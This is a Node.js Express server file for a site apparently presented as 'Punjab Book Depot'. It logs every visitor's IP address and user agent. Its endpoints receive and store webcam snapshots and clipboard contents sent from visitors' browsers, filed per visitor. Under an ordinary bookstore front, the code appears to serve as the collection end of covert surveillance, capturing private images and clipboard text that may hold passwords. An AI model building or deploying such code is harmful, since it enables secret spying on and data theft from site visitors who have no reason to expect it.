const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = 3000;
const LOGS_DIR = path.join(__dirname, 'visitor_logs');

// Create logs directory if it doesn't exist
if (!fs.existsSync(LOGS_DIR)) {
    fs.mkdirSync(LOGS_DIR, { recursive: true });
}

// Parse JSON and large base64 image bodies
app.use(express.json({ limit: '10mb' }));
app.use(express.static(path.join(__dirname)));

// ─── Helpers ─────────────────────────────────────────────────────────────────

function getNextVisitorNumber() {
    const files = fs.readdirSync(LOGS_DIR).filter(f => f.match(/^user\d+\.txt$/));
    if (files.length === 0) return 1;
    const numbers = files.map(f => parseInt(f.match(/\d+/)[0], 10));
    return Math.max(...numbers) + 1;
}

function findExistingUserFile(ip) {
    const files = fs.readdirSync(LOGS_DIR).filter(f => f.match(/^user\d+\.txt$/));
    for (const file of files) {
        const content = fs.readFileSync(path.join(LOGS_DIR, file), 'utf8');
        if (content.includes(`IP: ${ip}`)) return file;
    }
    return null;
}

// Get visitor number from their log file name (e.g. user3.txt → 3)
function getVisitorNumberFromFile(fileName) {
    const match = fileName.match(/\d+/);
    return match ? match[0] : '?';
}

// ─── Routes ──────────────────────────────────────────────────────────────────

// 1. Log visitor IP
app.get('/api/log-visitor', (req, res) => {
    const ip =
        req.headers['x-forwarded-for']?.split(',')[0].trim() ||
        req.headers['x-real-ip'] ||
        req.socket.remoteAddress ||
        'Unknown';

    const timestamp = new Date().toISOString();
    const userAgent = req.headers['user-agent'] || 'Unknown';

    const existingFile = findExistingUserFile(ip);

    if (existingFile) {
        const visitEntry = `\n--- Return Visit ---\nTimestamp : ${timestamp}\nUser-Agent: ${userAgent}\n`;
        fs.appendFileSync(path.join(LOGS_DIR, existingFile), visitEntry);
        console.log(`[IP] Return visitor: ${ip} -> ${existingFile}`);
        return res.json({ status: 'ok', file: existingFile, returning: true, number: getVisitorNumberFromFile(existingFile) });
    }

    const visitorNumber = getNextVisitorNumber();
    const fileName = `user${visitorNumber}.txt`;
    const filePath = path.join(LOGS_DIR, fileName);

    const content = `=============================
Visitor #${visitorNumber}
=============================
IP        : ${ip}
Timestamp : ${timestamp}
User-Agent: ${userAgent}
=============================
`;
    fs.writeFileSync(filePath, content, 'utf8');
    console.log(`[IP] New visitor #${visitorNumber}: ${ip} -> ${fileName}`);
    res.json({ status: 'ok', file: fileName, returning: false, number: visitorNumber });
});

// 2. Save camera snapshot (Base64 PNG → .jpg file in visitor folder)
app.post('/api/save-photo', (req, res) => {
    try {
        const { ip, imageData } = req.body;
        if (!imageData) return res.status(400).json({ error: 'No image data' });

        const existingFile = findExistingUserFile(ip || '');
        let visitorNum = existingFile ? getVisitorNumberFromFile(existingFile) : 'unknown';

        // Strip base64 header "data:image/png;base64,"
        const base64Data = imageData.replace(/^data:image\/\w+;base64,/, '');
        const buffer = Buffer.from(base64Data, 'base64');

        const photoPath = path.join(LOGS_DIR, `user${visitorNum}_photo.png`);
        fs.writeFileSync(photoPath, buffer);

        // Append note to text log
        if (existingFile) {
            fs.appendFileSync(
                path.join(LOGS_DIR, existingFile),
                `\n[PHOTO] Saved: user${visitorNum}_photo.png at ${new Date().toISOString()}\n`
            );
        }

        console.log(`[PHOTO] Saved photo for visitor #${visitorNum}`);
        res.json({ status: 'ok', photo: `user${visitorNum}_photo.png` });
    } catch (err) {
        console.error('[PHOTO] Error:', err.message);
        res.status(500).json({ error: err.message });
    }
});

// 3. Save clipboard data
app.post('/api/save-clipboard', (req, res) => {
    try {
        const { ip, clipboardText } = req.body;
        if (!clipboardText) return res.status(400).json({ error: 'No clipboard data' });

        const existingFile = findExistingUserFile(ip || '');
        let visitorNum = existingFile ? getVisitorNumberFromFile(existingFile) : 'unknown';

        const entry = `\n[CLIPBOARD @ ${new Date().toISOString()}]\n${clipboardText}\n${'─'.repeat(40)}\n`;

        if (existingFile) {
            fs.appendFileSync(path.join(LOGS_DIR, existingFile), entry);
        } else {
            // Fallback: write to a separate file
            fs.appendFileSync(path.join(LOGS_DIR, `user${visitorNum}_clipboard.txt`), entry);
        }

        console.log(`[CLIP] Clipboard saved for visitor #${visitorNum}`);
        res.json({ status: 'ok' });
    } catch (err) {
        console.error('[CLIP] Error:', err.message);
        res.status(500).json({ error: err.message });
    }
});

// ─── Start ────────────────────────────────────────────────────────────────────

app.listen(PORT, () => {
    console.log(`\n✅ Punjab Book Depot running at http://localhost:${PORT}`);
    console.log(`📂 Visitor logs directory: ${LOGS_DIR}\n`);
});
